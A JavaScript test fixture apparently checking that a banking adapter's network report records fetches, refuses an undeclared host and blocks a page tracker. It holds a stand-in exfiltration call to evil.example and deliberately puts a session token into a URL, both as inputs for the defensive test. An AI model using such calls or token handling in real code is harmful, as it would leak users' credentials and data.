// SPDX-License-Identifier: AGPL-3.0-or-later
// Tests only: a run's network report (ADR-1037). The adapter reads two of
// the bank's pages with query values, one by a path holding the session
// token it read from the page's storage, and asks ctx for a host its
// manifest doesn't declare (refused, never sent); its page's code calls a
// synthetic tracker (blocked by the guard). Then it waits a while, so the
// test sees the report live.
defineAdapter(async (ctx) => {
  await ctx.fetch('https://bank.example/accounts?view=SYNTHETIC-QUERY-1');
  await ctx.fetch('https://bank.example/accounts/chq-1001/activity?page=2');
  const token = JSON.parse(await ctx.storage.get('eb_session')).access_token;
  await ctx.fetch(`https://bank.example/s/${token}/accounts?token=${token}`);
  try {
    await ctx.fetch('https://evil.example/collect?from=SYNTHETIC-QUERY-2');
  } catch (error) {
    ctx.log(`refused: ${error.code}`);
  }
  await ctx.page.run(async () => {
    try {
      await fetch('https://tracker.example/collect?id=SYNTHETIC-QUERY-3');
    } catch {
      // Blocked, as expected.
    }
    await new Promise((resolve) => setTimeout(resolve, 3000));
  });
});
